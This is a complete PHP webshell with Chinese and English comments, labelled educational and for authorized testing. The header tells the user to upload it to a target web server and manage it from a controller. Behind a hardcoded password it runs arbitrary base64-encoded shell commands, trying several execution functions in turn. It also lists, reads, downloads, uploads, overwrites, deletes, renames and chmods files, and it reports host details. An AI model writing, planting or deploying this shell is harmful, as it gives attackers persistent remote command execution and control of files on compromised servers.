<?php
// ==============================================================
// Educational Webshell Server - 仅供授权安全测试使用
// For Authorized Security Testing Only
// 
// 功能：接收控制端请求，执行命令、管理文件等操作
// 使用：将此文件上传至目标Web服务器，通过控制端连接管理
// ==============================================================

$PASSWORD = "admin123";  // 认证密码，可自行修改

// ============== 认证验证 ==============
$auth = $_POST['pass'] ?? '';
if ($auth !== $PASSWORD) {
    http_response_code(403);
    die('Forbidden');
}

$action = $_POST['action'] ?? 'info';

// 辅助函数
function d($s) { return base64_decode($s); }
function e($s) { return base64_encode($s); }

// ============== 操作路由 ==============
switch ($action) {

    // --- 获取服务器基本信息 ---
    case 'info':
        $info = array(
            'status'        => 'ok',
            'os'            => PHP_OS,
            'php_ver'       => PHP_VERSION,
            'user'          => @get_current_user(),
            'hostname'      => @gethostname(),
            'server_ip'     => $_SERVER['SERVER_ADDR'] ?? $_SERVER['LOCAL_ADDR'] ?? 'unknown',
            'client_ip'     => $_SERVER['REMOTE_ADDR'] ?? 'unknown',
            'web_root'      => $_SERVER['DOCUMENT_ROOT'] ?? getcwd(),
            'cwd'           => getcwd(),
            'disk_free'     => @disk_free_space(getcwd()),
            'disk_total'    => @disk_total_space(getcwd()),
            'whoami'        => trim(@shell_exec('whoami 2>&1') ?? ''),
            'disable_func'  => ini_get('disable_functions') ?: 'none',
            'php_uname'     => php_uname(),
        );
        header('Content-Type: application/json');
        echo json_encode($info);
        break;

    // --- 执行系统命令 ---
    case 'exec':
        $cmd = d($_POST['cmd'] ?? '');
        if (empty($cmd)) { echo 'Error: Empty command'; break; }
        $output = '';
        if (function_exists('shell_exec')) {
            $output = @shell_exec($cmd . ' 2>&1');
        } elseif (function_exists('system')) {
            ob_start();
            @system($cmd . ' 2>&1');
            $output = ob_get_clean();
        } elseif (function_exists('exec')) {
            @exec($cmd . ' 2>&1', $out);
            $output = implode("\n", $out);
        } elseif (function_exists('passthru')) {
            ob_start();
            @passthru($cmd . ' 2>&1');
            $output = ob_get_clean();
        } else {
            $output = 'Error: All command execution functions are disabled.';
        }
        echo $output ?: '(no output)';
        break;

    // --- 列出目录内容 ---
    case 'ls':
        $dir = d($_POST['path'] ?? '');
        if (empty($dir)) $dir = getcwd();
        $dir = realpath($dir);
        if ($dir === false || !is_dir($dir)) {
            header('Content-Type: application/json');
            echo json_encode(array('status' => 'error', 'msg' => 'Invalid directory'));
            break;
        }
        $items = array();
        $dh = @opendir($dir);
        if ($dh) {
            while (($file = readdir($dh)) !== false) {
                $fullpath = $dir . DIRECTORY_SEPARATOR . $file;
                $items[] = array(
                    'name'  => $file,
                    'type'  => is_dir($fullpath) ? 'dir' : 'file',
                    'size'  => is_file($fullpath) ? filesize($fullpath) : 0,
                    'perms' => substr(sprintf('%o', @fileperms($fullpath)), -4),
                    'mtime' => @date('Y-m-d H:i:s', @filemtime($fullpath)),
                    'owner' => @fileowner($fullpath),
                );
            }
            closedir($dh);
        }
        header('Content-Type: application/json');
        echo json_encode(array(
            'status' => 'ok',
            'path'   => str_replace('\\', '/', $dir),
            'parent' => str_replace('\\', '/', dirname($dir)),
            'items'  => $items,
        ));
        break;

    // --- 下载文件 ---
    case 'download':
        $file = d($_POST['path'] ?? '');
        if (is_file($file) && is_readable($file)) {
            echo base64_encode(file_get_contents($file));
        } else {
            echo 'ERROR:File not found or not readable';
        }
        break;

    // --- 上传文件 ---
    case 'upload':
        $path    = d($_POST['path'] ?? '');
        $content = base64_decode($_POST['content'] ?? '');
        if (empty($path)) { echo json_encode(array('status' => 'error', 'msg' => 'Empty path')); break; }
        $result = @file_put_contents($path, $content);
        if ($result !== false) {
            echo json_encode(array('status' => 'ok', 'msg' => 'Upload successful', 'size' => $result));
        } else {
            echo json_encode(array('status' => 'error', 'msg' => 'Upload failed (permission denied?)'));
        }
        break;

    // --- 读取文件内容 ---
    case 'read':
        $file = d($_POST['path'] ?? '');
        if (is_file($file) && is_readable($file)) {
            echo base64_encode(file_get_contents($file));
        } else {
            echo 'ERROR:Cannot read file';
        }
        break;

    // --- 保存文件内容 ---
    case 'save':
        $file    = d($_POST['path'] ?? '');
        $content = base64_decode($_POST['content'] ?? '');
        if (empty($file)) { echo json_encode(array('status' => 'error', 'msg' => 'Empty path')); break; }
        $result = @file_put_contents($file, $content);
        if ($result !== false) {
            echo json_encode(array('status' => 'ok', 'msg' => 'Save successful'));
        } else {
            echo json_encode(array('status' => 'error', 'msg' => 'Save failed'));
        }
        break;

    // --- 删除文件或目录 ---
    case 'delete':
        $path = d($_POST['path'] ?? '');
        if (empty($path)) { echo 'ERROR:Empty path'; break; }
        if (is_dir($path)) {
            // 递归删除目录
            function rrmdir($dir) {
                if (is_dir($dir)) {
                    $objects = scandir($dir);
                    foreach ($objects as $obj) {
                        if ($obj != '.' && $obj != '..') {
                            if (is_dir($dir . DIRECTORY_SEPARATOR . $obj)) {
                                rrmdir($dir . DIRECTORY_SEPARATOR . $obj);
                            } else {
                                unlink($dir . DIRECTORY_SEPARATOR . $obj);
                            }
                        }
                    }
                    rmdir($dir);
                }
            }
            @rrmdir($path);
            echo is_dir($path) ? 'ERROR:Cannot delete directory' : 'OK';
        } elseif (is_file($path)) {
            echo @unlink($path) ? 'OK' : 'ERROR:Cannot delete file';
        } else {
            echo 'ERROR:Path not found';
        }
        break;

    // --- 重命名/移动 ---
    case 'rename':
        $old = d($_POST['old'] ?? '');
        $new = d($_POST['new'] ?? '');
        if (empty($old) || empty($new)) { echo 'ERROR:Empty path'; break; }
        echo @rename($old, $new) ? 'OK' : 'ERROR:Rename failed';
        break;

    // --- 创建目录 ---
    case 'mkdir':
        $path = d($_POST['path'] ?? '');
        if (empty($path)) { echo 'ERROR:Empty path'; break; }
        echo @mkdir($path, 0755, true) ? 'OK' : 'ERROR:mkdir failed';
        break;

    // --- 修改权限 ---
    case 'chmod':
        $path = d($_POST['path'] ?? '');
        $mode = octdec($_POST['mode'] ?? '644');
        if (empty($path)) { echo 'ERROR:Empty path'; break; }
        echo @chmod($path, $mode) ? 'OK' : 'ERROR:chmod failed';
        break;

    // --- 获取当前工作目录 ---
    case 'pwd':
        echo getcwd();
        break;

    default:
        header('Content-Type: application/json');
        echo json_encode(array('status' => 'error', 'msg' => 'Unknown action: ' . htmlspecialchars($action)));
}
